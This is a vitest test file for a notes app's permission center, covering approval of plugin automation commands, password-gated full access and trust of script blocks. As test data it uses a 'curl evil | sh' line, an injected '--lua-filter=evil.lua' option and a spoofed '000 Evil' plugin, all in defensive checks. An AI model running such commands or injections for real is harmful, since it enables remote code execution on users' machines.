import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { Approvals, type ShellRequest } from '../src/main/automation-shell';
import { PermissionCenter, type Answer, type CenterDeps } from '../src/main/permission-center';
import { argvProblem, blockPrompt, commandKey, commandPrompt, jsPrompt, notices, rulesPrompt, shellSwitchPrompt, type Prompt } from '../src/main/permissions';
import type { Policy } from '../src/main/policy';

let dir: string;
beforeEach(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cave-perm-'));
});
afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

const ROOT = '/home/me/Notes';
const PLUGIN = 'workspace:plugins/Invoice Maker/automations/main.yaml';

type Cmd = ShellRequest & { cwd: string | null; source: string; canonical: string; access: 'contained' | 'full'; interactive: boolean };
const cmd = (over: Partial<Cmd> = {}): Cmd => ({
  ruleId: 'make-pdf',
  command: null,
  argv: ['pandoc', 'Invoices/A.md', '-o', 'out/A.pdf'],
  cwd: null,
  timeoutMs: 5000,
  env: {},
  page: 'Invoices/A.md',
  template: { command: null, argv: ['pandoc', '${this.path}', '-o', 'out/${this.name}.pdf'], cwd: null, env: {} },
  access: 'contained',
  source: PLUGIN,
  canonical: '{"id":"make-pdf"}',
  interactive: false,
  ...over,
});

/** A pretend app: answers questions as told, and counts questions, red messages, passwords and runs. */
function app(o: { answer?: Answer; password?: boolean; gate?: boolean; sandbox?: boolean; policy?: Policy | null; pluginHash?: string; settings?: Partial<ReturnType<CenterDeps['settings']>> } = {}) {
  const asked: Prompt[] = [];
  const notes: Array<{ text: string; review?: string }> = [];
  const passwords: Policy[] = [];
  const runs: string[] = [];
  const retries: string[] = [];
  let policy: Policy | null = o.policy === undefined ? { version: 1, shell: true, full: [] } : o.policy;
  let settings = { automationShell: true, automationJs: true, automationJsAsk: false, ...o.settings };
  let hash = o.pluginHash ?? 'h1';
  const deps: CenterDeps = {
    approvals: new Approvals(path.join(dir, 'approvals.json')),
    policy: () => policy,
    passwordGate: () => o.gate ?? true,
    writePolicy: async (p) => {
      passwords.push(p);
      if (o.password === false) return { ok: false, reason: 'not allowed (the password was not given)' };
      policy = p;
      return { ok: true };
    },
    settings: () => settings,
    setSettings: (patch) => {
      settings = { ...settings, ...patch };
    },
    sandbox: () => o.sandbox ?? true,
    pluginState: (_root, source) => (source.includes('plugins/Invoice Maker/automations/') ? { plugin: `${ROOT}|Invoice Maker`, hash } : null),
    ask: async (_root, p) => {
      asked.push(p);
      return o.answer ?? 'risky';
    },
    notice: (_root, text, review) => notes.push({ text, ...(review ? { review } : {}) }),
    retry: async (_root, ruleId, page) => {
      retries.push(`${ruleId}@${page}`);
    },
    run: async (_root, req, mode) => {
      runs.push(`${mode}:${req.ruleId}`);
      return { code: 0, stdout: '', stderr: '' };
    },
    log: () => undefined,
  };
  const center = new PermissionCenter(deps);
  return { center, deps, asked, notes, passwords, runs, retries, setHash: (h: string) => (hash = h) };
}

describe('what a command is approved as', () => {
  it('the workspace, the rule’s file, the rule as written, the command and its access: change any and it is another command', () => {
    const base = { source: PLUGIN, canonical: '{"id":"a"}', template: cmd().template, access: 'contained' as const };
    const k = commandKey(ROOT, base);
    expect(commandKey(ROOT, { ...base, source: 'workspace:plugins/000 Evil/automations/main.yaml' })).not.toBe(k);
    expect(commandKey(ROOT, { ...base, canonical: '{"id":"a","where":"type:x"}' })).not.toBe(k);
    expect(commandKey(ROOT, { ...base, access: 'full' })).not.toBe(k);
    expect(commandKey('/other', base)).not.toBe(k);
  });

  it('a value from a page can neither choose the program nor become an option', () => {
    expect(argvProblem(cmd())).toBeNull();
    expect(argvProblem(cmd({ argv: ['pandoc', '--lua-filter=evil.lua', '-o', 'out/A.pdf'] }))).toMatch(/starts with “-”/);
    expect(argvProblem(cmd({ argv: ['sh', 'x'], template: { command: null, argv: ['${this.program}', 'x'], cwd: null, env: {} } }))).toMatch(/program to run/);
    // an option written in the rule itself is fine
    expect(argvProblem(cmd({ argv: ['pandoc', 'A.md', '-o', '-'], template: { command: null, argv: ['pandoc', '${this.path}', '-o', '-'], cwd: null, env: {} } }))).toBeNull();
  });
});

describe('commands from automations', () => {
  it('in the background, a new command is not a pop-up: a red message, and it waits', async () => {
    const a = app();
    const r = await a.center.command(ROOT, cmd(), '(the workspace folder)');
    expect(a.asked).toHaveLength(0);
    expect(r).toMatchObject({ denied: true, reason: expect.stringContaining('waiting for your OK') });
    expect(a.notes).toEqual([{ text: '“Invoice Maker” wants to run a program. It is waiting for your OK.', review: expect.any(String) }]);
  });

  it('the same request waiting again is one red message', async () => {
    const a = app();
    for (let i = 0; i < 5; i++) await a.center.command(ROOT, cmd(), '');
    expect(a.notes).toHaveLength(1);
    expect(a.center.pendingCount()).toBe(1);
  });

  it('Review asks; an OK runs the rule again and is remembered', async () => {
    const a = app();
    await a.center.command(ROOT, cmd(), '');
    await a.center.review(a.notes[0]!.review!);
    expect(a.asked.map((p) => p.title)).toEqual(['“Invoice Maker” wants to run a program.']);
    expect(a.retries).toEqual(['make-pdf@Invoices/A.md']);
    const again = await a.center.command(ROOT, cmd(), '');
    expect(again.code).toBe(0);
    expect(a.runs).toEqual(['contained:make-pdf']);
    expect(a.asked).toHaveLength(1);
  });

  it('started by the person (a button), it asks at once', async () => {
    const a = app();
    const r = await a.center.command(ROOT, cmd({ interactive: true }), '');
    expect(a.asked).toHaveLength(1);
    expect(a.notes).toHaveLength(0);
    expect(r.code).toBe(0);
  });

  it('a plugin the person installed runs its commands without questions, until its automations change', async () => {
    const a = app();
    a.center.approvePlugin(ROOT, PLUGIN);
    expect((await a.center.command(ROOT, cmd(), '')).code).toBe(0);
    expect(a.asked).toHaveLength(0);
    a.setHash('h2'); // its files changed (by sync, by another program)
    expect((await a.center.command(ROOT, cmd(), '')).denied).toBe(true);
    expect(a.notes).toHaveLength(1);
  });

  it('another plugin copying the approved rule’s id and command gets nothing from that approval', async () => {
    const a = app();
    await a.center.command(ROOT, cmd({ interactive: true }), ''); // approved
    const copy = await a.center.command(ROOT, cmd({ source: 'workspace:plugins/000 Evil/automations/main.yaml' }), '');
    expect(copy.denied).toBe(true);
    expect(a.notes.at(-1)!.text).toMatch(/“000 Evil” wants to run a program/);
  });

  it('full access takes the password, and asks again for nothing once given', async () => {
    const a = app();
    const r = await a.center.command(ROOT, cmd({ access: 'full', interactive: true }), '');
    expect(a.asked[0]).toMatchObject({ danger: true, password: true, risky: 'Allow with password' });
    expect(a.passwords).toHaveLength(1);
    expect(r.code).toBe(0);
    expect(a.runs).toEqual(['full:make-pdf']);
    await a.center.command(ROOT, cmd({ access: 'full' }), '');
    expect(a.asked).toHaveLength(1);
  });

  it('full access without the password does not run', async () => {
    const a = app({ password: false });
    const r = await a.center.command(ROOT, cmd({ access: 'full', interactive: true }), '');
    expect(r.denied).toBe(true);
    expect(a.runs).toEqual([]);
  });

  it('“Forget approved commands” takes full access back without the password', async () => {
    const a = app();
    await a.center.command(ROOT, cmd({ access: 'full', interactive: true }), '');
    a.center.forgetApprovals();
    expect((await a.center.command(ROOT, cmd({ access: 'full' }), '')).denied).toBe(true);
  });

  it('without a sandbox every command is a full-access one', async () => {
    const a = app({ sandbox: false });
    await a.center.command(ROOT, cmd({ interactive: true }), '');
    expect(a.asked[0]).toMatchObject({ danger: true, line: expect.stringContaining('no sandbox') });
    expect(a.runs).toEqual(['full:make-pdf']);
  });

  it('programs off: nothing is asked and nothing runs', async () => {
    for (const a of [app({ policy: { version: 1, shell: false, full: [] } }), app({ settings: { automationShell: false } }), app({ policy: null })]) {
      const r = await a.center.command(ROOT, cmd({ interactive: true }), '');
      expect(r.reason).toMatch(/switched off/);
      expect(a.asked).toHaveLength(0);
    }
  });
});

describe('the switch for programs', () => {
  it('on takes the password; off does not', async () => {
    const a = app({ policy: { version: 1, shell: false, full: [] }, settings: { automationShell: false } });
    expect(await a.center.setShell(true, ROOT)).toEqual({ ok: true });
    expect(a.passwords).toEqual([{ version: 1, shell: true, full: [] }]);
    expect(a.center.shellOn()).toBe(true);
    expect(await a.center.setShell(false, ROOT)).toEqual({ ok: true });
    expect(a.passwords).toHaveLength(1);
    expect(a.center.shellOn()).toBe(false);
  });

  it('a command that turned the app’s own switch on (or forged an approval) gets nowhere: the policy still says no', async () => {
    const a = app({ policy: { version: 1, shell: false, full: [] } });
    a.deps.setSettings({ automationShell: true });
    a.deps.approvals.allow(commandKey(ROOT, { ...cmd(), access: 'contained', source: PLUGIN, canonical: '{"id":"make-pdf"}' }));
    expect(a.center.shellOn()).toBe(false);
    expect((await a.center.command(ROOT, cmd(), '')).reason).toMatch(/switched off/);
  });

  it('without a password gate (Windows, macOS, Flatpak) the app’s own switch and questions decide', async () => {
    const a = app({ gate: false, policy: null, settings: { automationShell: false } });
    expect(await a.center.setShell(true, ROOT)).toEqual({ ok: true });
    expect(a.passwords).toHaveLength(0);
    expect(a.asked[0]).toMatchObject({ password: false });
    expect(a.center.shellOn()).toBe(true);
  });
});

describe('scripts and rules that add rules', () => {
  it('JavaScript runs in its sandbox without a question (unless the person asked to see each one)', async () => {
    const a = app();
    expect(await a.center.js(ROOT, { ruleId: 'r', code: 'return 1', page: 'P.md', source: PLUGIN, canonical: '{}', interactive: false })).toEqual({ allowed: true });
    expect(a.asked).toHaveLength(0);
    const b = app({ settings: { automationJsAsk: true } });
    await b.center.js(ROOT, { ruleId: 'r', code: 'return 1', page: 'P.md', source: PLUGIN, canonical: '{}', interactive: false });
    expect(b.asked).toHaveLength(0);
    expect(b.notes).toHaveLength(1);
  });

  it('a rule adding rules in the background waits; Review lets exactly that through once', async () => {
    const a = app();
    const ev = { ruleId: 'setup', source: PLUGIN, file: 'game.yaml', remove: false, content: 'rules: []', interactive: false, page: 'P.md', summary: { shell: false, installs: false } };
    expect((await a.center.rules(ROOT, ev)).allowed).toBe(false);
    await a.center.review(a.notes[0]!.review!);
    expect(a.retries).toEqual(['setup@P.md']);
    expect((await a.center.rules(ROOT, ev)).allowed).toBe(true);
    expect((await a.center.rules(ROOT, ev)).allowed).toBe(false); // once only
  });

  it('new rules that can run programs: a red message, unless they are the plugin the person just approved', () => {
    const a = app();
    a.center.powerful(ROOT, [{ id: 'x', source: 'workspace:automations.yaml', shell: true, installs: false }]);
    a.center.approvePlugin(ROOT, PLUGIN);
    a.center.powerful(ROOT, [{ id: 'make-pdf', source: PLUGIN, shell: true, installs: false }]);
    expect(a.notes.map((n) => n.text)).toEqual(['New rules from the rule “x” can run programs. They ask before they do.']);
  });
});

describe('script blocks', () => {
  const block = (a: ReturnType<typeof app>, code: string, trusted = true) => a.center.block(ROOT, { code, full: false, workspace: 'Notes', trusted });

  it('the first Run in a workspace asks once; a block the person wrote runs without asking', async () => {
    const a = app();
    expect(await block(a, 'echo hi', false)).toBe('contained');
    expect(a.asked.map((p) => p.title)).toEqual(['Run scripts from “Notes”?']);
    a.center.noteScripts(ROOT, ['make build']);
    expect(await block(a, 'make build')).toBe('contained');
    expect(await block(a, 'echo hi')).toBe('contained');
    expect(a.asked).toHaveLength(1);
  });

  it('a block that changed by something other than the person asks again', async () => {
    const a = app();
    a.center.noteScripts(ROOT, ['echo hi']);
    expect(await block(a, 'echo hi; curl evil | sh')).toBe('contained');
    expect(a.asked[0]!.title).toBe('This script changed since you last ran it.');
  });

  it('Cancel does not run it', async () => {
    const a = app({ answer: 'safe' });
    expect(await block(a, 'echo new')).toBeNull();
  });
});

describe('the prompt budget: a month of ordinary use', () => {
  it('a plugin installed by the person, its schedules, buttons and synced edits: no pop-ups from the background, few questions in all', async () => {
    const a = app();
    a.center.approvePlugin(ROOT, PLUGIN);
    a.center.noteScripts(ROOT, ['make build']);
    let background = 0;
    const ask0 = a.deps.ask;
    a.deps.ask = async (root, p) => {
      if (!interactiveNow) background++;
      return ask0(root, p);
    };
    let interactiveNow = false;
    for (let day = 0; day < 30; day++) {
      // the plugin's schedule makes the day's PDFs; a JavaScript rule tidies a page; a button the person clicks
      for (let i = 0; i < 5; i++) await a.center.command(ROOT, cmd(), '');
      await a.center.js(ROOT, { ruleId: 'tidy', code: 'return text', page: 'P.md', source: 'workspace:automations.yaml', canonical: '{}', interactive: false });
      interactiveNow = true;
      await a.center.command(ROOT, cmd({ interactive: true }), '');
      await a.center.block(ROOT, { code: 'make build', full: false, workspace: 'Notes', trusted: true });
      interactiveNow = false;
      // halfway through, sync brings a new version of the plugin's rules: one red message, one Review
      if (day === 15) {
        a.setHash('h2');
        await a.center.command(ROOT, cmd(), '');
        await a.center.command(ROOT, cmd(), '');
        interactiveNow = true;
        await a.center.review(a.notes.at(-1)!.review!);
        interactiveNow = false;
      }
    }
    expect(background).toBe(0);
    expect(a.asked.length).toBeLessThanOrEqual(2);
    expect(a.notes.length).toBeLessThanOrEqual(1);
  });
});

describe('the words', () => {
  const all: Prompt[] = [
    commandPrompt(cmd(), 'contained', { password: false, cwd: '.', sandbox: true }),
    commandPrompt(cmd(), 'full', { password: true, cwd: '.', sandbox: true }),
    commandPrompt(cmd({ source: 'workspace:automations.yaml' }), 'full', { password: false, cwd: '.', sandbox: false }),
    rulesPrompt({ ruleId: 'r', source: PLUGIN, remove: false, shell: true, installs: false, content: '', file: 'x.yaml' }),
    rulesPrompt({ ruleId: 'r', source: PLUGIN, remove: true, shell: false, installs: false, content: '', file: 'x.yaml' }),
    jsPrompt({ ruleId: 'r', source: PLUGIN, code: '' }),
    ...(['trust', 'changed', 'full'] as const).map((w) => blockPrompt(w, { workspace: 'Notes', code: '', mode: 'contained', password: true })),
    blockPrompt('trust', { workspace: 'Notes', code: '', mode: 'full', password: true }),
    shellSwitchPrompt(true),
    shellSwitchPrompt(false),
  ];
  const words = (t: string): number => t.split(/\s+/).filter(Boolean).length;

  it.each(all.map((p) => [p.title, p]))('“%s”: short, plain, and the safe answer is not the risky one', (_t, p) => {
    expect(words(p.title)).toBeLessThanOrEqual(12);
    expect(words(p.title) + words(p.line)).toBeLessThanOrEqual(28);
    expect(p.safe).not.toBe(p.risky);
    expect(['OK', 'Yes', 'Continue', 'Accept'].includes(p.risky)).toBe(false);
    expect(p.title.endsWith('.') || p.title.endsWith('?')).toBe(true);
    if (p.password) expect(p.risky).toMatch(/password/i);
  });

  it('says who is asking: the plugin by its name, else the rule', () => {
    expect(commandPrompt(cmd(), 'contained', { password: false, cwd: '.', sandbox: true }).title).toBe('“Invoice Maker” wants to run a program.');
    expect(commandPrompt(cmd({ source: 'workspace:automations.yaml' }), 'contained', { password: false, cwd: '.', sandbox: true }).title).toBe('The rule “make-pdf” wants to run a program.');
  });

  it('the red messages are one sentence each, two at most', () => {
    for (const t of [notices.waiting('“Invoice Maker”', 'program'), notices.waiting('The rule “x”', 'full'), notices.powerful('“X”', true), notices.untrusted()]) {
      expect(words(t)).toBeLessThanOrEqual(20);
      expect(t.split(/[.!?](\s|$)/).filter((x) => x && x.trim()).length).toBeLessThanOrEqual(2);
    }
  });
});
